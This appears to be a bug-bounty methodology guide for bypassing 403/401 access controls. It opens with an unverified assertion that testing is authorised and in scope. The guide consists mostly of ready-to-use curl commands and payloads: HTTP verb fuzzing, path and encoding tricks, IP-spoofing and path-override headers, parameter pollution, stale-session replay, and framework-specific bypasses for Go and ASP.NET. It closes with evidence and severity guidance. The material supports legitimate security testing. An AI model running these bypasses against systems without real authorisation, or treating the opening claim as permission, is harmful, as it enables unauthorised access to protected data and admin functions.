# 403/401 Bypass — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Path Normalization Mismatch** — Proxy/middleware returns 403 on `/admin` but backend accepts `//admin`, `/./admin/..`, `/admin/`, `/admin/.`
2. **HTTP Verb Bypass** — `GET /path` returns 403 but `POST /path` or `HEAD /path` returns 200
3. **Header-Based Trust** — Backend trusts `X-Forwarded-For: 127.0.0.1` or `X-Original-URL` to override path restrictions
4. **Protocol Downgrade** — HTTP/1.1 returns 403 but HTTP/1.0 or HTTP/2 returns 200
5. **Case Sensitivity Gap** — `/admin` returns 403 but `/Admin` or `/ADMIN` returns 200
6. **Encoding Bypass** — Raw path blocked but `%2e` (`.`), `%2f` (`/`), `%252e` (double-encode) accepted
7. **Stale Session Authorization** — Revoked user's tokens/sessions still grant access to protected resources
8. **Static File Middleware Order** — ASP.NET `UseStaticFiles()` before `UseAuthorization()` serves protected files

## Testing Methodology

### Step 1: HTTP Verb/Method Fuzzing

Test every HTTP method against the 403 endpoint:

```
# Standard methods
for METHOD in GET HEAD POST PUT DELETE PATCH OPTIONS TRACE CONNECT; do
  echo -n "$METHOD: "; curl -s -o /dev/null -w "%{http_code}" -X $METHOD https://TARGET/PATH
done

# Method override headers (send as GET/POST but override)
curl -s -H "X-HTTP-Method-Override: PUT" https://TARGET/PATH
curl -s -H "X-HTTP-Method: DELETE" https://TARGET/PATH
curl -s -H "X-Method-Override: PATCH" https://TARGET/PATH
```

Key checks:
- `HEAD` returning 200 with `Content-Length` means the resource exists and is accessible — find a way to exfiltrate content
- `TRACE` responses may reflect internal headers added by proxies (see TRACE reflection)
- `CONNECT` on Go `net/http` `ServeMux` skips path canonicalization — test with `curl --path-as-is -X CONNECT http://TARGET/../protected`
- State-changing methods (`PUT`, `DELETE`, `PATCH`) only when assessment scope permits

### Step 2: Path Fuzzing

Systematic path manipulation against the blocked path:

```
# Given /path returns 403, try every variant:

# Trailing/leading slash and dot
/path/
/path/.
/path/./
/path..
//path
//path//

# Parent traversal
/./path/..
/path/..;/
/anything/../path

# URL encoding tricks
/%2e/path           # encoded dot
/%2f/path           # encoded slash
/%252e/path         # double-encoded dot
/%ef%bc%8f/path     # Unicode fullwidth solidus (/)

# Semicolon insertion (Tomcat, Spring, some middleware)
/;/path
/.;/path
//;//path
/path;foo=bar

# Case variations
/PATH
/Path
/pAtH

# Extension tricks (Ruby, some frameworks)
/path.json
/path.html
/path.css
/path%00.html       # null byte (old PHP)

# Wildcard / API version bypass
/v1/path  (if /v3/path blocked)
/v2/path
```

For systematic Unicode fuzzing, iterate characters from SecLists `Fuzzing/Unicode.txt`:
- `/{FUZZ}path` — prefix insertion
- `/path{FUZZ}` — suffix insertion
- `/{FUZZ}/path` — segment insertion

### Step 3: HTTP Header Fuzzing

#### IP Spoofing Headers (Bypass IP-Based Restrictions)
```
# Try each header individually — backend may trust any of these
X-Forwarded-For: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Forwarded: 127.0.0.1
Forwarded-For: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-ProxyUser-Ip: 127.0.0.1
X-Original-URL: 127.0.0.1
Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
Cluster-Client-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
```

#### Path Override Headers
```
# These tell the backend to use a different path than what the proxy checked:
X-Original-URL: /admin/console
X-Rewrite-URL: /admin/console
```

#### Host Header Manipulation
```
# Try internal hostnames or localhost
Host: localhost
Host: 127.0.0.1
Host: internal-admin.target.com
Host: target.com:8080

# Remove Host header entirely
curl -H "Host:" https://TARGET/PATH
```

#### User-Agent Fuzzing
Some WAFs/middleware whitelist certain user agents (crawlers, internal services):
```
User-Agent: Googlebot/2.1
User-Agent: Mozilla/5.0 (compatible; bingbot/2.0)
User-Agent: internal-health-check
```

### Step 4: Protocol Version Manipulation

```
# Force HTTP/1.0 (may bypass HTTP/1.1-only middleware)
curl --http1.0 https://TARGET/PATH

# Force HTTP/2 (may bypass HTTP/1.1-only proxy rules)
curl --http2 https://TARGET/PATH

# Force HTTP/1.1 explicitly
curl --http1.1 https://TARGET/PATH
```

Different protocol versions may hit different code paths in reverse proxies, leading to inconsistent authorization enforcement.

### Step 5: Parameter Manipulation

When an API endpoint returns 403:
```
# Wrap value in array
{"id": 111}       → 403
{"id": [111]}     → 200?

# Nest the value
{"id": 111}       → 403
{"id":{"id":111}} → 200?

# JSON parameter pollution
{"user_id":"legit_id","user_id":"victim_id"}

# Query string parameter pollution
?user_id=ATTACKER&user_id=VICTIM

# Add admin parameter
?id=124&isAdmin=true
?id=124&admin=1
?id=124&role=admin
?id=124&debug=true

# Boundary values
?id=-1
?id=0
?id=99999999
```

### Step 6: Session/Authorization State Reuse

Test for stale authorization after privilege changes:

1. **Collect credentials as User B** (member/low-priv):
   - Session cookie, access token, refresh token, API keys, PATs
   - Open WebSocket/SSE connections
   - Share links created by B
2. **As Admin A**: remove B from team / downgrade B / disable B
3. **Replay B's credentials immediately AND after 5-15 minutes**:
   - Try one read and one write that only the old role allowed
   - Use refresh token to get new access token — check if claims still carry old role
   - Check if WebSocket connections keep receiving events

Also check:
- Session-scoped boolean reuse: pass a verification check for one resource, then test if the flag authorizes a different resource/user
- Thread-local identity leakage in batched RPC (DWR, gRPC batch): a pre-auth method loads a privileged identity, later method in same batch uses it

### Step 7: Infrastructure & Miscellaneous

```
# Direct IP access (bypass CDN/proxy restrictions)
# Resolve the target's real IP, then:
curl -H "Host: target.com" http://REAL_IP/admin

# CNAME resolution bypass
dig target.com CNAME
# If CNAME points to known service, try accessing that directly

# HTTP→HTTPS or HTTPS→HTTP toggle
curl http://TARGET/PATH   # if HTTPS returns 403
curl https://TARGET/PATH  # if HTTP returns 403

# Check Wayback Machine for historical access
# https://web.archive.org/web/*/TARGET/PATH

# Stress test (rate limiting may differ from auth)
for i in $(seq 1 50); do curl -s -o /dev/null -w "%{http_code}\n" https://TARGET/PATH; done
```

### Step 8: ASP.NET Core Static File Bypass

If target runs ASP.NET Core:
1. Request a known document/uploaded file anonymously vs authenticated
2. Compare response bytes (not just status — a login-page 200 is not access)
3. Check if sensitive files sit in `wwwroot` served before `UseAuthorization()`
4. Look for `MapStaticAssets` with `ShortCircuit()` or anonymous metadata

### Step 9: Go net/http CONNECT Bypass

If target runs Go:
```
# CONNECT method skips ServeMux path canonicalization
curl --path-as-is -X CONNECT http://TARGET/../protected
curl --path-as-is -X CONNECT http://TARGET/./protected/.

# Compare with normal method
curl http://TARGET/protected
```

## Evidence Collection

For each bypass found:
1. **Blocked request**: Full request + 403 response proving the restriction exists
2. **Bypass request**: Full request + 200 response (or other success status) proving the bypass works
3. **Impact proof**: Show the actual content/action that was accessed — a 200 status alone is not enough if the body is an error page or redirect
4. **Confirm authorization boundary**: The bypass must cross an actual authorization boundary — accessing a public page via a weird path is not a vulnerability

## Severity Guidelines

- **Critical**: Bypass grants access to admin panels, user data, or sensitive operations
- **High**: Bypass exposes internal APIs, debug endpoints, or allows state-changing actions
- **Medium**: Bypass reveals non-trivial information or accesses restricted but non-sensitive features
- **Low**: Bypass only reveals existence of protected resources or minor information
- **Informational**: Path normalization inconsistency with no security impact

## Common False Positives

- 200 response that returns a login/redirect page (check body, not just status)
- Path returns different content but no authorization boundary is crossed
- Verb change triggers a different handler that is intentionally public
- Header injection changes routing to a public endpoint
- Cached responses from CDN that were legitimately public at cache time
